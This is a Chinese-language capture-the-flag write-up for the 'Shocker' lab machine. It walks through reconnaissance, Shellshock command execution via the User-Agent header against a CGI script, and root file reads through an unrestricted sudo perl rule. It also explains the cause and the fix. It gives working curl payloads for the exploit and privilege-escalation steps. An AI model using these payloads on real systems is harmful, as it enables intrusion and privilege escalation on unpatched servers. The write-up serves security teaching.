# Shocker 题解

本题从初始靶机开始，依次完成服务侦察、CGI 资源发现、Shellshock 命令执行、普通用户 Flag 获取、sudo 授权枚举和 Root Flag 获取。

## 端口与 Web 侦察

启动靶机后，在攻击沙箱中设置当前实例分配的私网地址：

~~~bash
$ read -r -p 'Target IP: ' TARGET_IP
$ nmap -sC -sV -p- "$TARGET_IP"
~~~

扫描结果中的关键端口摘录：

~~~text
PORT      STATE SERVICE
80/tcp    open  http
2222/tcp  open  ssh
~~~

当前靶机开放 HTTP TCP 80 和 SSH TCP 2222。SSH 禁用密码与键盘交互认证，本题不依赖 SSH 登录。

~~~bash
$ curl -i "http://$TARGET_IP/"
~~~

首页返回 HTTP 200，页面只有简短提示：

~~~text
Don't Bug Me!
~~~

页面没有链接到维护脚本。继续枚举目录和 CGI 脚本：

~~~bash
$ ffuf -w /usr/share/wordlists/dirb/common.txt:FUZZ -u "http://$TARGET_IP/FUZZ/" -ic
~~~

目录枚举中应注意 cgi-bin 这一结果。目录响应可能为 403；当前健康检查允许目录请求返回 403 或 404，因此不要把目录列表失败当作脚本不存在。

重点观察 cgi-bin。当前目录不允许列出文件，可能返回 403；这只说明目录列表被禁止，不代表目录内的脚本无法访问。

~~~bash
$ ffuf -w /usr/share/wordlists/dirb/small.txt:FUZZ -u "http://$TARGET_IP/cgi-bin/FUZZ.sh" -ic
~~~

关键结果摘录（仅列命中路径和 HTTP 状态）：

~~~text
user    [Status: 200]
~~~

当前目标中能发现 user.sh。用普通 GET 请求确认它确实是动态 CGI，而不是静态页面：

~~~bash
$ curl -i "http://$TARGET_IP/cgi-bin/user.sh"
~~~

响应中的固定内容为：

~~~text
HTTP/1.1 200 OK
Content-Type: text/plain

Just an uptime test script
~~~

正文后面还有 uptime 输出；运行时间和负载会随实例变化，不应把某次动态数值当作固定答案。

## Shellshock：通过 HTTP Header 执行命令

Apache 的原生 mod_cgi 会将 HTTP 请求头转换为 CGI 环境变量。User-Agent 对应 HTTP_USER_AGENT。当前脚本由未修补的 GNU Bash 4.3 执行；CVE-2014-6271 的问题是 Bash 导入环境中的函数定义时，错误地继续解析定义之后的内容。

因此，利用请求不需要先登录 SSH，也不需要建立反向 Shell。攻击端只需将函数形状的环境值放进 User-Agent，后面的命令就会在 CGI 进程的身份下执行。下面的 printf 先输出 CGI 响应头分隔符，避免命令结果被 Apache 当作无效响应头。

~~~bash
$ curl -i \
  -H "User-Agent: () { :;}; printf 'Content-Type: text/plain\\r\\n\\r\\n'; /usr/bin/id" \
  "http://$TARGET_IP/cgi-bin/user.sh"
~~~

目标响应中的身份字段摘录：

~~~text
uid=1001(shelly)
~~~

这条 id 输出来自目标 HTTP 响应。它证明命令由 CGI 进程以 shelly 身份执行；它不是攻击沙箱本机的 id，也不表示已经获得交互式 Shell。

## 读取 User Flag

已确认 CGI 命令以 shelly 身份执行。直接通过同一条 HTTP 利用路径读取普通用户的 Flag 文件：

~~~bash
$ curl -sS \
  -H "User-Agent: () { :;}; printf 'Content-Type: text/plain\\r\\n\\r\\n'; /bin/cat /home/shelly/user.txt" \
  "http://$TARGET_IP/cgi-bin/user.sh"
~~~

响应正文返回当前实例的完整 User Flag：

~~~text
TTP{...}
~~~

TTP{...} 只是格式占位符；提交本次实例实际返回的值。完成 User Flag 后，继续检查 sudo 授权并取得 Root Flag。

## 枚举 sudo 授权

Shellshock 提供的是每次 HTTP 请求触发一次命令执行的能力，因此这里的 sudo 也必须通过 CGI 请求发给目标执行。不要在攻击沙箱直接输入 sudo -l；那样检查的是沙箱自己的授权。

~~~bash
$ curl -sS \
  -H "User-Agent: () { :;}; printf 'Content-Type: text/plain\\r\\n\\r\\n'; /usr/bin/sudo -n -l" \
  "http://$TARGET_IP/cgi-bin/user.sh"
~~~

目标授权列表中的关键规则为：

~~~text
(root) NOPASSWD: /usr/bin/perl
~~~

-l 表示列出当前用户的 sudo 授权，-n 表示不进行交互式密码询问。该规则允许 shelly 以 root 身份运行 /usr/bin/perl，而且没有限制 Perl 的参数。由于 Perl 是通用解释器，这项授权实际上允许用户选择要由 root 执行的 Perl 程序。

## 通过 Perl 读取 Root Flag

不需要启动交互式 root shell。利用 sudo 授权的 Perl 直接读取受保护文件即可；这也是当前靶机的网络 E2E 所验证的路径。

~~~bash
$ curl -sS \
  -H "User-Agent: () { :;}; printf 'Content-Type: text/plain\\r\\n\\r\\n'; /usr/bin/sudo -n /usr/bin/perl -e 'open(F, q{<}, q{/root/root.txt}) or die \$!; print while <F>'" \
  "http://$TARGET_IP/cgi-bin/user.sh"
~~~

响应正文返回当前实例的 Root Flag：

~~~text
TTP{...}
~~~

提交实际响应中的完整值即可完成本题。这里的 Perl 进程由 sudo 以 root 身份执行，读取的是靶机容器内的 /root/root.txt；并不代表获得了宿主机权限。

## 漏洞原因与修复

第一处问题是 Apache CGI 将请求头传入未修补的 GNU Bash 4.3，旧版 Bash 在导入函数定义时错误解析其后的内容，形成 Shellshock 命令执行。第二处问题是 sudoers 允许普通用户以 root 身份运行没有参数限制的 Perl 通用解释器。

应升级 Bash、移除不必要的 CGI 接口，并撤销通用解释器的宽泛 sudo 授权。需要委派管理操作时，使用权限最小、由管理员控制且不能被普通用户修改的固定程序。

## 参考资料

- dua2z3rr，Shocker Walkthrough - Shellshock Vulnerability & Perl Sudo Exploitation（2025-10-22 发布，2026-09-01 更新）：https://dua2z3rr.github.io/posts/Shocker-Walkthrough/
- Strikoder，Shocker writeup & walkthrough：https://strikoder.com/writeups/shocker
- RFC 3875 §4.1.18：https://datatracker.ietf.org/doc/html/rfc3875#section-4.1.18
- CVE-2014-6271：https://access.redhat.com/security/cve/cve-2014-6271
- sudoers(5)：https://man7.org/linux/man-pages/man5/sudoers.5.html
